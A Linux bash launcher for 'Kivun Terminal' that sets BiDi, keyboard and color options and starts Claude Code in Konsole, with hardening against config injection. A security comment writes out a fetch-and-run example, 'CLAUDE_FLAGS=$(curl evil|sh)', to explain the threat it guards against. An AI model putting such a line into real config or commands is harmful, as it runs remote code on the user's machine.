#!/bin/bash
# Kivun Terminal — Linux launcher
# Reads ~/.config/kivun-terminal/config.txt, applies keyboard layout and
# BiDi settings, then spawns Konsole with the KivunTerminal profile running
# Claude Code in the chosen folder.
#
# Usage:
#   kivun-terminal                    # launches in $HOME (or folder picker)
#   kivun-terminal /path/to/folder    # launches in the given folder

set -u

LOG_FILE="${KIVUN_LOG:-$HOME/.local/share/kivun-terminal/launch.log}"
mkdir -p "$(dirname "$LOG_FILE")" 2>/dev/null || true

log() { echo "[$(date '+%H:%M:%S')] $1" | tee -a "$LOG_FILE"; }

log "=== Kivun Terminal launcher ==="
log "User: $USER | Display: ${DISPLAY:-<none>} | Wayland: ${WAYLAND_DISPLAY:-<none>}"

# --- Load config ---
CONFIG_FILE="$HOME/.config/kivun-terminal/config.txt"
RESPONSE_LANGUAGE="english"
TEXT_DIRECTION="rtl"
TERMINAL_COLOR="kivun"
KEYBOARD_TOGGLE="true"
FOLDER_PICKER="false"
CLAUDE_FLAGS=""
KIVUN_BIDI_WRAPPER="on"
# BiDi rendering tuning knobs. The wrapper (kivun-claude-bidi/lib/injector.js)
# already honors these on every platform; these defaults + the parse/export
# below let Linux users tune them from config.txt the same way Windows can.
KIVUN_BIDI_STRIP_BULLET="on"
KIVUN_BIDI_STRIP_INCOMING="auto"
KIVUN_BIDI_BRACKET_RTL_RUNS="off"
KIVUN_BIDI_DUMP_RAW="off"
# RTL cost optimizer — EXPERIMENT (#98), off by default. MEASURED as no
# token saving (see config.txt / PR #102 / #84); piped input only.
KIVUN_RTL_COST_OPTIMIZER="off"
KIVUN_RTL_COST_OPTIMIZER_SCAFFOLD="on"
KIVUN_RTL_COST_OPTIMIZER_SHOW_PREVIEW="on"
KIVUN_RTL_COST_OPTIMIZER_SHOW_ESTIMATE="on"
KIVUN_RTL_COST_OPTIMIZER_AUDIT="on"
trim() {
    # Pure-bash whitespace trim. Avoids `xargs` which both strips quotes
    # and globs unquoted special characters against the CWD (so a config
    # value of `*` or `?` would expand to the file list).
    local s="$1"
    s="${s#"${s%%[![:space:]]*}"}"
    s="${s%"${s##*[![:space:]]}"}"
    printf '%s' "$s"
}
if [ -f "$CONFIG_FILE" ]; then
    # `|| [[ -n "$key" ]]` handles a missing trailing newline: without
    # it, a config file that doesn't end in \n drops its last key=value.
    while IFS='=' read -r key value || [[ -n "$key" ]]; do
        [[ "$key" =~ ^[[:space:]]*# ]] && continue
        [[ -z "$key" ]] && continue
        key=$(trim "$key")
        value=$(trim "$value")
        case "$key" in
            RESPONSE_LANGUAGE)   RESPONSE_LANGUAGE="$value" ;;
            TEXT_DIRECTION)      TEXT_DIRECTION="$value" ;;
            TERMINAL_COLOR)      TERMINAL_COLOR="$value" ;;
            KEYBOARD_TOGGLE)     KEYBOARD_TOGGLE="$value" ;;
            FOLDER_PICKER)       FOLDER_PICKER="$value" ;;
            CLAUDE_FLAGS)        CLAUDE_FLAGS="$value" ;;
            KIVUN_BIDI_WRAPPER)  KIVUN_BIDI_WRAPPER="$value" ;;
            KIVUN_BIDI_STRIP_BULLET)      KIVUN_BIDI_STRIP_BULLET="$value" ;;
            KIVUN_BIDI_STRIP_INCOMING)    KIVUN_BIDI_STRIP_INCOMING="$value" ;;
            KIVUN_BIDI_BRACKET_RTL_RUNS)  KIVUN_BIDI_BRACKET_RTL_RUNS="$value" ;;
            KIVUN_BIDI_DUMP_RAW)          KIVUN_BIDI_DUMP_RAW="$value" ;;
            KIVUN_RTL_COST_OPTIMIZER)               KIVUN_RTL_COST_OPTIMIZER="$value" ;;
            KIVUN_RTL_COST_OPTIMIZER_SCAFFOLD)      KIVUN_RTL_COST_OPTIMIZER_SCAFFOLD="$value" ;;
            KIVUN_RTL_COST_OPTIMIZER_SHOW_PREVIEW)  KIVUN_RTL_COST_OPTIMIZER_SHOW_PREVIEW="$value" ;;
            KIVUN_RTL_COST_OPTIMIZER_SHOW_ESTIMATE) KIVUN_RTL_COST_OPTIMIZER_SHOW_ESTIMATE="$value" ;;
            KIVUN_RTL_COST_OPTIMIZER_AUDIT)         KIVUN_RTL_COST_OPTIMIZER_AUDIT="$value" ;;
        esac
    done < "$CONFIG_FILE"
fi
log "Config: lang=$RESPONSE_LANGUAGE dir=$TEXT_DIRECTION color=$TERMINAL_COLOR kb=$KEYBOARD_TOGGLE picker=$FOLDER_PICKER bidi=$KIVUN_BIDI_WRAPPER"
log "BiDi tuning: strip_bullet=$KIVUN_BIDI_STRIP_BULLET strip_incoming=$KIVUN_BIDI_STRIP_INCOMING bracket_rtl_runs=$KIVUN_BIDI_BRACKET_RTL_RUNS dump_raw=$KIVUN_BIDI_DUMP_RAW rtl_optimizer=$KIVUN_RTL_COST_OPTIMIZER"

# Decide which binary the tmp launch script will invoke. Wrapper is
# default-on in v1.1.0. Resolution order:
#   1. Bundled wrapper at ~/.local/share/kivun-terminal/kivun-claude-bidi/
#      (deployed by install.sh; npm install runs at install time, or here
#      on first launch if install skipped it because node was missing).
#   2. Anything called `kivun-claude-bidi` on PATH (manual installs).
#   3. Unwrapped `claude` with a loud WARNING.
ensure_wrapper_installed() {
    # Returns 0 and echoes the wrapper binary path if usable; non-zero on failure.
    local dst="$HOME/.local/share/kivun-terminal/kivun-claude-bidi"
    local bin="$dst/bin/kivun-claude-bidi"
    [ -d "$dst" ] || return 1

    chmod +x "$bin" 2>/dev/null || true

    # npm install guard — same stamp pattern as the WSL launcher. Reinstall
    # only if node_modules is missing or package.json is newer than the stamp.
    local stamp="$dst/node_modules/.kivun-install-stamp"
    if [ ! -f "$stamp" ] || [ "$dst/package.json" -nt "$stamp" ]; then
        if command -v npm >/dev/null 2>&1; then
            log "Installing wrapper deps (one-time, ~5-15s) — npm install --production"
            (cd "$dst" && npm install --production --no-audit --no-fund) >> "$LOG_FILE" 2>&1
            local rc=$?
            if [ $rc -ne 0 ]; then
                log "ERROR: npm install failed (rc=$rc); see $LOG_FILE"
                return 1
            fi
            mkdir -p "$(dirname "$stamp")"
            touch "$stamp"
        else
            log "ERROR: npm not on PATH; cannot install wrapper deps. Install Node.js + npm and relaunch."
            return 1
        fi
    fi

    [ -x "$bin" ] || return 1
    printf '%s' "$bin"
    return 0
}

CLAUDE_EXEC="claude"
if [ "$KIVUN_BIDI_WRAPPER" = "on" ]; then
    if WRAPPER_BIN=$(ensure_wrapper_installed); then
        CLAUDE_EXEC="$WRAPPER_BIN"
        log "BiDi wrapper active: $CLAUDE_EXEC"
    elif command -v kivun-claude-bidi >/dev/null 2>&1; then
        CLAUDE_EXEC="kivun-claude-bidi"
        log "BiDi wrapper active (PATH fallback): kivun-claude-bidi"
    else
        log "WARNING: KIVUN_BIDI_WRAPPER=on but wrapper unavailable; using unwrapped claude"
    fi
fi

# --- Resolve target folder ---
TARGET_DIR=""
if [ $# -ge 1 ] && [ -n "${1:-}" ]; then
    TARGET_DIR="$1"
elif [ "$FOLDER_PICKER" = "true" ]; then
    # Pick the native helper for the current DE. On KDE, kdialog is
    # already installed and doesn't pull GTK; on GNOME/Xfce/etc, zenity
    # is the portable choice. If both are present, honor the DE hint.
    PREFER_KDIALOG=""
    [[ "${XDG_CURRENT_DESKTOP:-}" =~ (KDE|Plasma) ]] && PREFER_KDIALOG=1
    if [ -n "$PREFER_KDIALOG" ] && command -v kdialog >/dev/null 2>&1; then
        TARGET_DIR=$(kdialog --getexistingdirectory "$HOME" \
            --title "Select folder to open with Kivun Terminal" 2>/dev/null)
    elif command -v zenity >/dev/null 2>&1; then
        TARGET_DIR=$(zenity --file-selection --directory \
            --title="Select folder to open with Kivun Terminal" 2>/dev/null)
    elif command -v kdialog >/dev/null 2>&1; then
        TARGET_DIR=$(kdialog --getexistingdirectory "$HOME" \
            --title "Select folder to open with Kivun Terminal" 2>/dev/null)
    fi
fi
[ -z "$TARGET_DIR" ] && TARGET_DIR="$HOME"
[ ! -d "$TARGET_DIR" ] && TARGET_DIR="$HOME"
log "Target folder: $TARGET_DIR"

# --- Refresh Konsole profile + color scheme ---
# Redeploy on every launch so config changes (BiDi on/off) take effect even
# if the user edited config.txt without reinstalling.
KONSOLE_DIR="$HOME/.local/share/konsole"
mkdir -p "$KONSOLE_DIR"

if [ "$TEXT_DIRECTION" = "rtl" ]; then
    BIDI_ENABLED="true"
    BIDI_LINE_LTR="false"
else
    BIDI_ENABLED="false"
    BIDI_LINE_LTR="true"
fi

# Resolve TERMINAL_COLOR into a background/foreground (same spec as the WSL
# edition): named themes (kivun/dark/black/white), "default" (Konsole's own
# look, no custom scheme), or a custom #RRGGBB / #RGB. Text color auto-picked.
kivun_resolve_color() {
    local v hexbody r g b lum
    v=$(printf '%s' "$1" | tr '[:upper:]' '[:lower:]')
    case "$v" in
        ''|default) KIVUN_USE_SCHEME=0; return ;;
        kivun) KIVUN_BG_RGB="200,230,255"; KIVUN_FG_RGB="12,12,12";   KIVUN_USE_SCHEME=1; return ;;
        dark)  KIVUN_BG_RGB="30,30,30";   KIVUN_FG_RGB="242,242,242"; KIVUN_USE_SCHEME=1; return ;;
        black) KIVUN_BG_RGB="12,12,12";   KIVUN_FG_RGB="242,242,242"; KIVUN_USE_SCHEME=1; return ;;
        white) KIVUN_BG_RGB="255,255,255"; KIVUN_FG_RGB="12,12,12";   KIVUN_USE_SCHEME=1; return ;;
    esac
    if [[ "$v" =~ ^#([0-9a-f]{6}|[0-9a-f]{3})$ ]]; then
        hexbody="${v#\#}"
        if [ ${#hexbody} -eq 3 ]; then
            hexbody="${hexbody:0:1}${hexbody:0:1}${hexbody:1:1}${hexbody:1:1}${hexbody:2:1}${hexbody:2:1}"
        fi
        r=$((16#${hexbody:0:2})); g=$((16#${hexbody:2:2})); b=$((16#${hexbody:4:2}))
        lum=$(( (299 * r + 587 * g + 114 * b) / 1000 ))
        KIVUN_BG_RGB="$r,$g,$b"
        if [ "$lum" -ge 128 ]; then KIVUN_FG_RGB="12,12,12"; else KIVUN_FG_RGB="242,242,242"; fi
        KIVUN_USE_SCHEME=1
        return
    fi
    log "WARNING - Unrecognized TERMINAL_COLOR '$1'; keeping Konsole default theme"
    KIVUN_USE_SCHEME=0
}
kivun_resolve_color "$TERMINAL_COLOR"
if [ "$KIVUN_USE_SCHEME" = "1" ]; then
    USE_KIVUN_COLORS="ColorScheme=ColorSchemeNoam"
else
    USE_KIVUN_COLORS="# ColorScheme not set — using Konsole default"
fi

# Claude Code's own colors have to fit Kivun's background: its "dark" theme (the
# usual saved choice) is almost unreadable on the light blue default. The theme
# goes into Kivun's own settings file only (the one passed with --settings); the
# user's settings are read here, never written. Left as the user chose: a theme
# that already fits, "auto", a custom theme, and TERMINAL_COLOR=default.
# KEEP IN EXACT SYNC with payload/kivun-launch.sh (tools/test-statusline.js compares them).
kivun_fit_theme() {
    local want="" file="$HOME/.local/share/kivun-terminal/settings.json"
    [ -f "$file" ] && command -v node >/dev/null 2>&1 || return 0
    if [ "$KIVUN_USE_SCHEME" = "1" ]; then
        # kivun_resolve_color gives a light background dark text (12,12,12).
        if [ "$KIVUN_FG_RGB" = "12,12,12" ]; then want="light"; else want="dark"; fi
    fi
    node - "$file" "$want" >> "$LOG_FILE" 2>&1 <<'THEMEEOF' || log "WARNING - could not fit Claude's theme to the background"
const fs = require('fs');
const [file, want] = process.argv.slice(2);
const savedIn = f => {
  try { return JSON.parse(fs.readFileSync(process.env.HOME + f, 'utf8').replace(/^\uFEFF/, '')).theme; } catch (e) {}
};
const saved = String(savedIn('/.claude/settings.json') || savedIn('/.claude.json') || '');
const keep = !want || saved.split('-')[0] === want || saved === 'auto' || saved.startsWith('custom:');
const variant = /^(?:light|dark)(-daltonized|-ansi)$/.exec(saved);
const theme = keep ? undefined : want + (variant ? variant[1] : '');
console.log('INFO - Claude theme: saved=' + (saved || 'none') + ', this session=' + (theme || 'as saved'));
const settings = JSON.parse(fs.readFileSync(file, 'utf8'));
if (settings.theme !== theme) {
  settings.theme = theme;   // undefined: JSON.stringify leaves the key out
  fs.writeFileSync(file + '.' + process.pid, JSON.stringify(settings, null, 2) + '\n');
  fs.renameSync(file + '.' + process.pid, file);
}
THEMEEOF
}
kivun_fit_theme

# Default to Miriam Mono CLM (Hebrew-first monospace); fall back to the
# always-present FreeMono if it is not installed. Re-evaluated every launch,
# so installing Culmus later upgrades the font on the next start.
if fc-list 2>/dev/null | grep -qiE "miriam *mono *clm"; then
    KIVUN_FONT="Miriam Mono CLM"
else
    KIVUN_FONT="FreeMono"
fi
cat > "$KONSOLE_DIR/KivunTerminal.profile" <<PROF
[Appearance]
$USE_KIVUN_COLORS
Font=$KIVUN_FONT,12,-1,5,50,0,0,0,0,0

[Cursor Options]
CursorShape=0
CustomCursorColor=0,80,200
UseCustomCursorColor=true

[General]
Name=Kivun Terminal
Parent=FALLBACK/
LocalTabTitleFormat=Kivun Terminal
RemoteTabTitleFormat=Kivun Terminal

[Scrolling]
HistorySize=10000
ScrollBarPosition=1
# No colored bar at the left edge beside lines that just scrolled in: Claude
# redraws all the time, so it would flash on every reply.
HighlightScrolledLines=false

[Terminal Features]
BlinkingCursorEnabled=true
BidiEnabled=$BIDI_ENABLED
BidiLineLTR=$BIDI_LINE_LTR
PROF
log "Konsole profile refreshed (BiDi=$BIDI_ENABLED)"

# Regenerate the color scheme from the resolved TERMINAL_COLOR so named themes
# and custom hex actually change the colors (install.sh lays down a kivun default;
# this overwrites it per config on every launch). Skipped for default, where the
# profile above omits ColorScheme= and Konsole shows its own look.
if [ "$KIVUN_USE_SCHEME" = "1" ]; then
# Yellow and grey text has to stay readable on the chosen background as well:
# a dark amber on a light background, a mid grey on a dark one.
if [ "$KIVUN_FG_RGB" = "12,12,12" ]; then
    KIVUN_YELLOW_RGB="128,98,0"; KIVUN_YELLOW2_RGB="110,84,0"; KIVUN_GREY_RGB="0,0,0"
else
    KIVUN_YELLOW_RGB="193,156,0"; KIVUN_YELLOW2_RGB="171,138,0"; KIVUN_GREY_RGB="130,130,130"
fi
cat > "$KONSOLE_DIR/ColorSchemeNoam.colorscheme" <<CS
[Background]
Color=$KIVUN_BG_RGB

[BackgroundFaint]
Color=$KIVUN_BG_RGB

[BackgroundIntense]
Color=$KIVUN_BG_RGB

[Color0]
Color=12,12,12

[Color0Faint]
Color=12,12,12

[Color0Intense]
Color=$KIVUN_GREY_RGB

[Color1]
Color=197,15,31

[Color1Faint]
Color=197,15,31

[Color1Intense]
Color=255,19,40

[Color2]
Color=19,161,14

[Color2Faint]
Color=19,161,14

[Color2Intense]
Color=15,128,11

[Color3]
Color=$KIVUN_YELLOW_RGB

[Color3Faint]
Color=$KIVUN_YELLOW_RGB

[Color3Intense]
Color=$KIVUN_YELLOW2_RGB

[Color4]
Color=0,0,160

[Color4Faint]
Color=0,0,160

[Color4Intense]
Color=0,0,120

[Color5]
Color=136,23,152

[Color5Faint]
Color=136,23,152

[Color5Intense]
Color=105,18,117

[Color6]
Color=0,90,160

[Color6Faint]
Color=0,90,160

[Color6Intense]
Color=0,60,140

[Color7]
Color=204,204,204

[Color7Faint]
Color=204,204,204

[Color7Intense]
Color=94,94,94

[Foreground]
Color=$KIVUN_FG_RGB

[ForegroundFaint]
Color=$KIVUN_FG_RGB

[ForegroundIntense]
Color=$KIVUN_FG_RGB

[General]
Anchor=0.5,0.5
Blur=false
ColorRandomization=false
Description=Color Scheme Noam
FillStyle=Tile
Opacity=1
Wallpaper=
WallpaperFlipType=NoFlip
WallpaperOpacity=1

[Selection]
Color=50,255,241
CS
log "Konsole color scheme refreshed (bg=$KIVUN_BG_RGB fg=$KIVUN_FG_RGB)"
fi

# --- Keyboard layout toggle (X11 only — setxkbmap doesn't work on Wayland) ---
# NOTE: this is the NATIVE-Linux launcher. The "match ALL Windows input languages"
# multi-layout cycle in payload/kivun-launch.sh is WSL-ONLY — it reads the Windows
# registry via reg.exe over interop. There is no Windows registry here, so this
# launcher keeps the classic English + PRIMARY pair. Do NOT add reg.exe here.
if [ "$KEYBOARD_TOGGLE" = "true" ] && [ -n "${DISPLAY:-}" ] && command -v setxkbmap >/dev/null 2>&1; then
    case "$RESPONSE_LANGUAGE" in
        english)     KBD_PRIMARY="us" ;;
        hebrew)      KBD_PRIMARY="il" ;;
        arabic)      KBD_PRIMARY="ara" ;;
        persian)     KBD_PRIMARY="ir" ;;
        urdu)        KBD_PRIMARY="pk" ;;
        kurdish)     KBD_PRIMARY="iq" ;;
        pashto)      KBD_PRIMARY="af" ;;
        sindhi)      KBD_PRIMARY="pk" ;;
        yiddish)     KBD_PRIMARY="il" ;;
        syriac)      KBD_PRIMARY="sy" ;;
        dhivehi)     KBD_PRIMARY="il" ;;
        nko)         KBD_PRIMARY="ml" ;;
        adlam)       KBD_PRIMARY="ml" ;;
        mandaic)     KBD_PRIMARY="il" ;;
        samaritan)   KBD_PRIMARY="il" ;;
        dari)        KBD_PRIMARY="af" ;;
        uyghur)      KBD_PRIMARY="cn" ;;
        balochi)     KBD_PRIMARY="pk" ;;
        kashmiri)    KBD_PRIMARY="in" ;;
        shahmukhi)   KBD_PRIMARY="pk" ;;
        azeri-south) KBD_PRIMARY="ir" ;;
        jawi)        KBD_PRIMARY="my" ;;
        turoyo)      KBD_PRIMARY="sy" ;;
        *)           KBD_PRIMARY="il" ;;
    esac
    setxkbmap -layout "${KBD_PRIMARY},us" -option "" -option grp:alt_shift_toggle 2>/dev/null \
        && log "Keyboard: ${KBD_PRIMARY},us with Alt+Shift toggle" \
        || log "Keyboard: setxkbmap failed (likely Wayland)"
fi

# --- Build language prompt for Claude ---
# Shared map normally lives at ~/.local/share/kivun-terminal/languages.sh.
# When running directly from a source checkout during local testing, fall
# back to ../payload/languages.sh so a missing installed map does not
# silently drop the Hebrew/RTL-safe prompt.
LANG_PROMPT=""
SOURCE_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" >/dev/null 2>&1 && pwd || printf '%s' '')"
LANG_MAP=""
for candidate in \
    "$HOME/.local/share/kivun-terminal/languages.sh" \
    "$SOURCE_DIR/../payload/languages.sh" \
    "$SOURCE_DIR/payload/languages.sh"
do
    if [ -f "$candidate" ]; then
        LANG_MAP="$candidate"
        break
    fi
done
if [ -n "$LANG_MAP" ]; then
    # shellcheck disable=SC1090
    . "$LANG_MAP"
    LANG_PROMPT=$(kivun_lang_prompt "$RESPONSE_LANGUAGE")
else
    log "WARNING: language prompt map not found; Claude will not receive localized response instructions"
fi

# Split the flag text into words the way a shell does: spaces separate words, and
# "..." or '...' keeps a value with spaces in one piece (\" is a quote character).
# Nothing is evaluated: $(...), backticks, * and \ stay plain text. If a quote is
# never closed, the text is split at spaces only.
# Each --append-system-prompt value goes to KIVUN_PROMPT, after the language
# prompt, so Claude gets one prompt that holds both.
# KEEP IN EXACT SYNC in payload/kivun-launch.sh, payload/kivun-direct.sh and
# linux/kivun-launch.sh (tools/test-launch-flags.sh compares them).
kivun_split_flags() {
    # $1 = flag text, $2 = language prompt. Sets KIVUN_ARGS and KIVUN_PROMPT.
    local text="$1" c quote="" word="" open="" i
    local -a words=()
    for (( i = 0; i < ${#text}; i++ )); do
        c="${text:i:1}"
        if [ "$c" = '\' ] && [ "${text:i+1:1}" = '"' ] && [ "$quote" != "'" ]; then
            word+='"'; open=1; i=$((i + 1))
        elif [ -n "$quote" ]; then
            if [ "$c" = "$quote" ]; then quote=""; else word+="$c"; fi
        else
            case "$c" in
                '"'|"'") quote="$c"; open=1 ;;
                ' '|$'\t'|$'\r'|$'\n')
                    [ -n "$open" ] && words+=("$word")
                    word=""; open="" ;;
                *) word+="$c"; open=1 ;;
            esac
        fi
    done
    [ -n "$open" ] && words+=("$word")
    [ -n "$quote" ] && read -r -a words <<< "$text"

    KIVUN_ARGS=()
    KIVUN_PROMPT="$2"
    for (( i = 0; i < ${#words[@]}; i++ )); do
        case "${words[i]}" in
            --append-system-prompt)   i=$((i + 1)); word="${words[i]:-}" ;;
            --append-system-prompt=*) word="${words[i]#*=}" ;;
            *) KIVUN_ARGS+=("${words[i]}"); continue ;;
        esac
        [ -n "$word" ] && KIVUN_PROMPT+="${KIVUN_PROMPT:+$'\n'}$word"
    done
    return 0
}
kivun_split_flags "$CLAUDE_FLAGS" "$LANG_PROMPT"

# Note: we intentionally do NOT kill the user's existing Konsole windows.
# On Linux (unlike WSL where each launch is a fresh container), the user
# may have real Konsole sessions open that we'd kill as a side effect.

# --- Build inner script that Konsole will execute ---
# Use $HOME/.cache (user-owned, 0700 perms) instead of /tmp. Tmpdir-based
# paths are world-writable with sticky bit: a malicious local user could
# pre-create /tmp/kivun-claude-launch-<UID>.sh as a symlink to ~/.bashrc
# and have us clobber it via `cat >`. ~/.cache has no such exposure.
CACHE_DIR="${XDG_CACHE_HOME:-$HOME/.cache}/kivun-terminal"
mkdir -p "$CACHE_DIR" 2>/dev/null || true
chmod 700 "$CACHE_DIR" 2>/dev/null || true
LAUNCH_TMP="$CACHE_DIR/claude-launch.sh"
rm -f "$LAUNCH_TMP" 2>/dev/null || true

KT_SETTINGS="$HOME/.local/share/kivun-terminal/settings.json"

# SECURITY (#2): write config-derived values to a separate env file that
# the tmp launcher sources. The tmp script itself is built with a QUOTED
# heredoc so nothing from the parent's environment is interpolated into
# the script body. Without this, a malicious config like
#   CLAUDE_FLAGS=$(curl evil|sh)
# would bake `$(curl evil|sh)` as literal text into the tmp script, then
# bash would evaluate it when the script ran — full RCE on every launch.
# With printf %q'd (or `declare -p`, which quotes the same way) values in a
# sourced env file, the flags become plain strings; bash's parameter expansion
# of a variable does NOT re-run command substitution on that value.
ENV_FILE="$CACHE_DIR/launch-env.sh"
{
    printf 'KT_SETTINGS=%q\n'   "$KT_SETTINGS"
    # The flags (one array entry per word) and the prompt.
    declare -p KIVUN_ARGS KIVUN_PROMPT
    printf 'CLAUDE_EXEC=%q\n'   "$CLAUDE_EXEC"
    # Export the BiDi knobs so the wrapper child (injector.js) inherits them.
    printf 'export KIVUN_BIDI_STRIP_BULLET=%q\n'     "$KIVUN_BIDI_STRIP_BULLET"
    printf 'export KIVUN_BIDI_STRIP_INCOMING=%q\n'   "$KIVUN_BIDI_STRIP_INCOMING"
    printf 'export KIVUN_BIDI_BRACKET_RTL_RUNS=%q\n' "$KIVUN_BIDI_BRACKET_RTL_RUNS"
    printf 'export KIVUN_BIDI_DUMP_RAW=%q\n'         "$KIVUN_BIDI_DUMP_RAW"
    # RTL cost optimizer experiment knobs (#98) — wrapper child inherits.
    printf 'export KIVUN_RTL_COST_OPTIMIZER=%q\n'               "$KIVUN_RTL_COST_OPTIMIZER"
    printf 'export KIVUN_RTL_COST_OPTIMIZER_SCAFFOLD=%q\n'      "$KIVUN_RTL_COST_OPTIMIZER_SCAFFOLD"
    printf 'export KIVUN_RTL_COST_OPTIMIZER_SHOW_PREVIEW=%q\n'  "$KIVUN_RTL_COST_OPTIMIZER_SHOW_PREVIEW"
    printf 'export KIVUN_RTL_COST_OPTIMIZER_SHOW_ESTIMATE=%q\n' "$KIVUN_RTL_COST_OPTIMIZER_SHOW_ESTIMATE"
    printf 'export KIVUN_RTL_COST_OPTIMIZER_AUDIT=%q\n'         "$KIVUN_RTL_COST_OPTIMIZER_AUDIT"
} > "$ENV_FILE"
chmod 600 "$ENV_FILE"

cat > "$LAUNCH_TMP" <<'LAUNCHEOF'
#!/bin/bash -l
echo "==============================================="
echo " Kivun Terminal — starting Claude Code"
echo "==============================================="
echo ""

# Load config-derived values written by the parent launcher. Each value
# was printf %q'd or written by `declare -p`, so any shell metacharacters are
# escaped; the assignment restores them as literal strings (no command
# substitution).
ENV_FILE="${XDG_CACHE_HOME:-$HOME/.cache}/kivun-terminal/launch-env.sh"
if [ -f "$ENV_FILE" ]; then
    . "$ENV_FILE"
fi
: "${KT_SETTINGS:=}"
: "${KIVUN_PROMPT:=}"
: "${CLAUDE_EXEC:=claude}"

# v1.4.0: per-profile env vars from kivun-env.txt (KEY=VAL one per line,
# # comments allowed). On Windows this file is written by the picker HTA;
# on Linux without a picker, users can drop it manually until a Linux
# picker ships. Read with a while-read loop (NOT `source`) so values are
# treated as literal strings — `source` would re-evaluate $(...) and
# backticks in user-provided values, recreating the same RCE class the
# CLAUDE_FLAGS printf %q hardening above guards against.
KIVUN_ENV_FILE="$HOME/.config/kivun-terminal/kivun-env.txt"
if [ -f "$KIVUN_ENV_FILE" ]; then
    while IFS= read -r raw_line || [ -n "$raw_line" ]; do
        # strip trailing CR (CRLF files), leading/trailing whitespace
        line="${raw_line%$'\r'}"
        line="${line#"${line%%[![:space:]]*}"}"
        line="${line%"${line##*[![:space:]]}"}"
        # skip blanks and comments
        [ -z "$line" ] && continue
        [ "${line#\#}" != "$line" ] && continue
        # split on first '=' only (preserves '=' inside VAL)
        key="${line%%=*}"
        val="${line#*=}"
        # validate KEY: alphanumeric + underscore, leading non-digit.
        # Picker enforces this Windows-side; we re-check Linux-side
        # since hand-edited files don't go through the picker.
        case "$key" in
            ''|*[!A-Za-z0-9_]*) continue ;;
            [0-9]*)              continue ;;
        esac
        export "$key=$val"
    done < "$KIVUN_ENV_FILE"
fi

# `command -v` resolves both PATH lookups (`claude`) and absolute paths
# (the wrapper binary). For absolute paths, `command -v` succeeds only if
# the file is executable — so handle that case explicitly to give a
# wrapper-specific error rather than the generic "install claude" message.
case "$CLAUDE_EXEC" in
    /*)
        if [ ! -x "$CLAUDE_EXEC" ]; then
            echo "ERROR: BiDi wrapper not executable at: $CLAUDE_EXEC"
            echo ""
            echo "Try (one of):"
            echo "  chmod +x \"$CLAUDE_EXEC\""
            echo "  rm -rf \"$(dirname "$(dirname "$CLAUDE_EXEC")")\" && re-run linux/install.sh"
            echo "  set KIVUN_BIDI_WRAPPER=off in ~/.config/kivun-terminal/config.txt"
            echo ""
            echo "Press Enter to close."
            read -r
            exit 1
        fi
        ;;
    *)
        if ! command -v "$CLAUDE_EXEC" >/dev/null 2>&1; then
            echo "ERROR: '$CLAUDE_EXEC' not found in PATH."
            echo "PATH: $PATH"
            echo ""
            echo "Install it with:"
            echo "  curl -fsSL https://claude.ai/install.sh -o /tmp/c.sh && bash /tmp/c.sh latest"
            echo ""
            echo "Press Enter to close."
            read -r
            exit 1
        fi
        ;;
esac

echo "Claude:  $CLAUDE_EXEC"
echo "Folder:  $(pwd)"
echo ""

# Build claude args as an array so paths with spaces (e.g. a HOME with a
# space in it) and flag values with spaces don't get word-split. Any $(...)
# or backticks inside the flags are LITERAL TEXT and are passed as-is to
# claude, not re-evaluated by the shell.
ARGS=()
[ -f "$KT_SETTINGS" ] && ARGS+=(--settings "$KT_SETTINGS")
[ -n "$KIVUN_PROMPT" ] && ARGS+=(--append-system-prompt "$KIVUN_PROMPT")

# Resume-flag safety net, the same as in payload/kivun-launch.sh. If the flags
# ask to resume (--continue / -c / --resume / -r) but this folder has no prior
# conversation, Claude exits at once with "No conversation found to continue".
# Detect that fast failure and open a FRESH session once.
# Spaces inside a word become _ here, so only whole words count as a flag.
case " ${KIVUN_ARGS[*]// /_} " in
    *" --continue "*|*" -c "*|*" --resume "*|*" -r "*|*" --resume="*) KIVUN_RESUMING=1 ;;
    *) KIVUN_RESUMING=0 ;;
esac

KIVUN_START=$(date +%s 2>/dev/null || echo 0)
"$CLAUDE_EXEC" "${ARGS[@]}" "${KIVUN_ARGS[@]}"
EXIT_CODE=$?
KIVUN_END=$(date +%s 2>/dev/null || echo 0)

# Only when it failed FAST (<10s): a session the user worked in and then quit
# lasts longer than that and is never run again.
if [ "$EXIT_CODE" -ne 0 ] && [ "$KIVUN_RESUMING" = "1" ] && [ $(( KIVUN_END - KIVUN_START )) -lt 10 ]; then
    # Leave out the resume flags (and the id after --resume), one word per line.
    mapfile -t KIVUN_ARGS < <(printf '%s\n' "${KIVUN_ARGS[@]}" \
        | sed -E ':a; /^(--continue|-c|--resume=.*)$/d; /^(--resume|-r)$/{$d;N;/\n-/!d;s/^[^\n]*\n//;ba}')
    echo ""
    echo "==============================================="
    echo " No previous conversation found in this folder."
    echo " Starting a fresh Claude session instead..."
    echo "==============================================="
    echo ""
    "$CLAUDE_EXEC" "${ARGS[@]}" "${KIVUN_ARGS[@]}"
    EXIT_CODE=$?
fi

echo ""
echo "==============================================="
echo " Claude exited with code $EXIT_CODE"
echo "==============================================="
echo "Press Enter to close."
read -r
LAUNCHEOF
chmod +x "$LAUNCH_TMP"

# --- Launch Konsole ---
cd "$TARGET_DIR" || cd "$HOME"
log "Launching: konsole --profile KivunTerminal --workdir $TARGET_DIR -e $LAUNCH_TMP"
exec konsole --profile KivunTerminal --workdir "$TARGET_DIR" -e "$LAUNCH_TMP"
